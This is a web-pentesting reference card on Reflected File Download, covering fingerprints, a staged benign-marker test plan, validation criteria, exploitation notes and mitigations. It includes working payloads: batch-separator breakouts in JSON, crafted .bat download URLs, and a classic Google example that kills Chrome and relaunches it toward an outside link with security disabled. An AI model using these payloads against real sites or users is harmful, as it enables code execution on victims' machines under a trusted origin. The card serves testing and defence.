# Reflected File Download (RFD)

`pentesting-web/reflected-file-download.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/reflected-file-download.md)

> A trusted site reflects attacker input into a downloadable response whose filename/extension the attacker controls via the URL, so the victim downloads e.g. setup.bat from the real domain and running it executes attacker commands.

## Fire when you see (fingerprints)
- JSON / JSONP API endpoints that echo input (callback params, error messages echoing invalid value/path, stored data fetched by id)
- Response header Content-Disposition: attachment WITHOUT a filename parameter
- Permissive routing / REST APIs that still reflect input for unknown paths
- Endpoints that accept extra path segments or path parameters (;) and still reflect
- Missing X-Content-Type-Options: nosniff on reflective JSON/text/plain responses
- Frameworks choosing response format from URL extension (e.g. Spring MVC)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm the three RFD requirements are plausibly present — (a) an endpoint **reflecting** input in the body (JSONP `callback=`, JSON echo, error echoing the invalid value/path, stored-by-id data), (b) permissive routing accepting extra `/` or `;` segments (**filename**), (c) a response that **downloads** (`Content-Disposition: attachment` w/o `filename`, or sniffable `Content-Type` w/o `nosniff`) · *expect:* reflection + at least one of filename/download control · *→* pass: P1 · fail: no reflection, or fixed safe filename + `nosniff` → class closed, stop.
- [P0.2] controlled test only — **your own browser/VM on current Windows** as the victim; proxy on; capture baseline of the reflective endpoint (body + headers). Floor: benign payload (`calc`/marker) only, **never a weaponized command and never delivered to real users**.

**P1 · Surface mapping**
- [P1.1] enumerate reflective sinks: JSONP `callback=` params, JSON APIs echoing input, errors echoing invalid value/path, REST routes reflecting unknown-path input — one line each.
- [P1.2] per sink, record `Content-Type`, presence/absence of `Content-Disposition` (and whether it carries `filename`), and `X-Content-Type-Options: nosniff` — this decides the download rung.
- [P1.3] flag frameworks that pick response format from the URL extension (e.g. Spring MVC, CVE-2015-5211) — eases the filename step.

**P2 · Detection probes**
- [P2.1] *do (reflection/breakout):* send `"||calc||`, `"&calc&`, `%0acalc%0a` into the reflected param (use the Payloads block) · *expect:* `"`, `|`, `&` or the line feed return **unencoded** · *→* pass: P3 · fail: fully encoded → next. Note: JSON `\"` can still break out in a `.bat` (batch escapes with `^`, not `\`); a `\x22` char-escape would be safe.
- [P2.2] *do (filename):* append an executable path — `/api/search/setup.bat?q=...` and `/api/search;/setup.bat;/setup.bat?q=...` · *expect:* body still reflected **and** the browser derives `setup.bat` as the name (IE/FF honor `;`; Chrome/Opera drop after the last `;`, so the doubled form yields `setup.bat` everywhere but Safari) · *→* pass: P3 · fail: extra segments 404 → no filename control.
- [P2.3] *do (download force):* inspect headers — `Content-Disposition: attachment` **without** `filename` (worst case), else JSON/`text/plain` + no `nosniff` + reflected non-printable chars (MIME-sniff download) · *expect:* response downloads rather than renders · *→* pass: P3 · fail: fixed filename or `nosniff` blocks it.
- [P2.4] *do (JSONP):* `?callback=calc` on a JSONP endpoint · *expect:* callback reflected verbatim = one-command RFD · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* in your own current-Windows browser, open the crafted URL (trusted **target** origin, benign `calc`/marker, chosen `.bat`) · *expect:* the file downloads **from the target domain**, has the extension you chose, and your command sits where `cmd.exe`/WSH would execute it · *→* pass: P4. Floor: benign marker, your own VM.

**P4 · Exploitation ladder**
- [P4.1] *do:* open the downloaded `.bat`/`.cmd` in your VM and confirm it runs the **benign** marker (e.g. `calc` or a file-write marker) · *expect:* marker executes = end-to-end RFD proven · *→* **one-shot proof, STOP.** Floor: benign only; no real-victim delivery.
- [P4.2] *do:* vary the interpreter to show breadth — `.hta` (mshta), `.js`/`.vbs`/`.wsf`/`.wsh` (WSH) with the same benign marker · *expect:* chosen interpreter runs the marker · *→* demonstrates the sink isn't `.bat`-only. Floor: benign, own VM.

**P5 · Escalation & chaining**
- [P5.1] ceiling: the file executes attacker commands as if from the trusted site — every browser indicator shows the trusted origin — demonstrated by the benign marker running from the target-named download. The actual victim-run is the user's own action; do not stage against real users.
- [P5.2] chain: cross-ref **XSSI / Cross-Site Script Inclusion** for JSONP abuse on the same `callback=` endpoint; the `<a download>` vector now needs a link injected **inside a target-origin page** (browsers honor `download` only same-origin/`blob:`/`data:`) — pivot when an HTML-injection/XSS sink exists on the trusted origin.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline (reflective req/resp + headers), the crafted URL, the downloaded file (name + content) from the target origin, before/after of the benign marker executing in your VM, raw req/resp, screenshot/HAR showing the trusted-origin download bar. Run the 8-gate. Severity = demonstrated ceiling (RFD from a trusted origin = typically Medium–High, social-engineering-gated — be honest about the required victim interaction). No weaponized command.

**P7 · Write-back**
- record confirmed / refuted (fixed safe filename, `nosniff` + non-sniffable type, extra segments 404, reflection fully encoded) / blocked-by-control + evidence ref to this card's `## Live results` and engagement memory; note which sink + which filename/download branch landed. Refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a headless fetch of the crafted TARGET-origin URL satisfies all three RFD requirements at once — (1) the reflected breakout byte (`"`, `|`, `&`, or an unencoded LF) returns UNENCODED in an interpreter-executable position, (2) the browser derives the attacker-chosen executable filename+extension from the URL, (3) the response is forced to download — and opening the file in a controlled current-Windows VM runs the BENIGN marker. All three + marker execution, not any one alone.
- **Success shapes:** reflection sink — JSONP `callback=` (one-command RFD), JSON echo, error echoing the invalid value/path, stored-by-id data; breakout — batch separators `&`/`||`/`&&` and unencoded `%0a` (note: JSON `\"` still closes the string in a `.bat` since batch escapes with `^` not `\`; a `\x22` char-escape is safe = true negative); filename — extra `/` segments on permissive routers, or path-parameter `;` (IE/FF honor `;`; Chrome/Opera drop after the last `;`, so `api;/setup.bat;/setup.bat` yields `setup.bat` everywhere but Safari); download — `Content-Disposition: attachment` without `filename` (worst case), else sniffable `Content-Type` (JSON / `text/plain` + non-printable chars) with no `nosniff`; interpreters — `.bat`/`.cmd` (cmd.exe), `.js`/`.jse`/`.vbs`/`.vbe`/`.wsf`/`.wsh` (WSH), `.hta` (mshta). A fixed safe filename, or `nosniff` on a non-sniffable type, = refute.
- **Benign proof (floor):** benign marker only (`calc` / a file-write marker) on the trusted TARGET origin, opened in the operator's OWN current-Windows VM; one end-to-end marker execution, then STOP — never a weaponized command, never delivered to real users (the `<a download>` vector needs a link injected inside a target-origin page).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Medium–High — the file executes attacker commands as if from the trusted origin (every browser indicator shows it); the required victim open/run is recorded as precondition (`UI:R`), be honest about the social-engineering gate.
- **Fallback:** clean deterministic oracle (three-requirement HTTP check + benign-marker execution in a controlled VM).

**Dedup:** per-input · key = each reflective sink (host + route-template + the reflected param / JSONP `callback`) × the filename/download vector — each needs its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Three requirements: input Reflected in body + attacker-controlled Filename from URL + browser forced to Download
- Send reflected values "||calc||, "&calc&, %0acalc%0a and check whether " | & or line feed return unencoded
- Note: JSON escapes " as \" but batch escapes with ^ not \, so \" still closes the quoted string in a .bat — backslash-escaped quotes may remain exploitable; \x22 char-escape avoids breakout
- Filename test: append path like /api/search/setup.bat?q=... and /api/search;/setup.bat;/setup.bat?q=... and confirm body still reflected
- Check headers: Content-Disposition: attachment without filename = worst case (download + name from URL); else download depends on Content-Type + MIME sniffing
- Confirm on current Windows browsers: verify downloaded file name, chosen extension, and that the command sits where the interpreter executes it


## Exploitation
- Batch command separators in reflected JSON value: & (run both), || (run on failure), && (run on success), unencoded 0x0a line feed (new command line)
- Validated JSONP callback alone runs one command, e.g. ?callback=calc (classically chained with a prior drive-by download whose filename the RFD file then runs)
- Extra / segments build executable filename on permissive routers; path parameters (;) ignored by Java Servlet containers but used by browsers to name the file
- Browser quirks: IE/Firefox name /api;/setup.bat as setup.bat; Chrome/Opera drop everything after last ; → api;/setup.bat;/setup.bat yields setup.bat everywhere except Safari
- Force download: Content-Disposition: attachment without filename; or rely on Content-Type (JSON/text/plain + non-printable chars + no nosniff triggers MIME-sniff download)


## Escalation
- Victim opens file → cmd.exe / Windows Script Host / mshta executes attacker commands as if from the trusted site (all browser indicators show trusted origin)


## Bypasses
- RFD works even when reflected value is correctly JSON/JS escaped — the file is interpreted by cmd.exe/WSH, not the browser
- nosniff and fixed Content-Disposition filename are the mitigations it defeats when absent


## Payloads
```
{"a":"rfd\"&calc&","b":"b"}
{"a":"rfd\"||calc||","b":"b"}
{"a":"rfd\"&calc&&mspaint&&","b":"b"}
{"a":"rfd[0x0a]calc[0x0a]","b":"b"}
https://target/api/search;/setup.bat;/setup.bat?q="||calc||
?callback=calc (JSONP one-command)
https://www.google.com/s;/ChromeSetup.bat;/ChromeSetup.bat?gs_ri=psy-ab&q="||taskkill /F /IM ch*|md||start chrome pi.vu/B2jk --disable-web-security --disable-popup-blocking||
Windows exts: .bat .cmd (cmd.exe); .js .jse .vbs .vbe .wsf .wsh (WSH); .hta (mshta.exe)
```


## Notes
- The <a download> vector now needs the link injected inside a page of the target origin — browsers honor download only for same-origin/blob:/data: URLs
- Spring MVC guidance (CVE-2015-5211): add Content-Disposition with safe filename f.txt for unrecognized extensions
- Mitigations: fixed safe filename on API responses, exact URL mapping (404 extra segments), encode don't escape, JSONP callback allowlist + custom header/CSRF token + nosniff


## Related
- XSSI / Cross-Site Script Inclusion (JSONP abuses)
